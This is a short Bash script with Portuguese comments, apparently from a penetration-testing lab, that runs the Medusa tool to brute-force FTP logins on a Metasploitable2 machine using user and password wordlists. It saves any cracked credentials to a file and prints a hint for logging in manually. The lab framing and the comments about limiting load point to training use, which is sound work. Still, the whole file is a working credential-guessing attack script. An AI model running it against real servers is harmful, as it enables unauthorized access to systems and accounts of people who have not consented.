#!/bin/bash
# =============================================================
# 02_ftp_bruteforce.sh
# Ataque de força bruta ao serviço FTP do Metasploitable2 usando Medusa.
# =============================================================

TARGET="${1:-192.168.56.101}"
USERS="../wordlists/usuarios.txt"
PASSWORDS="../wordlists/senhas.txt"

echo "[*] Alvo: $TARGET"
echo "[*] Iniciando força bruta FTP com Medusa..."

medusa -h "$TARGET" \
       -U "$USERS" \
       -P "$PASSWORDS" \
       -M ftp \
       -t 4 \
       -f \
       -O "resultado_ftp_${TARGET}.txt"

# -t 4   -> 4 tentativas em paralelo (evita sobrecarregar o laboratório)
# -f     -> interrompe ao achar a primeira combinação válida por host
# -O     -> salva o resultado em arquivo, para evidência/documentação

echo "[+] Resultado salvo em resultado_ftp_${TARGET}.txt"
echo
echo "Dica de validação manual após achar a credencial:"
echo "  ftp $TARGET"
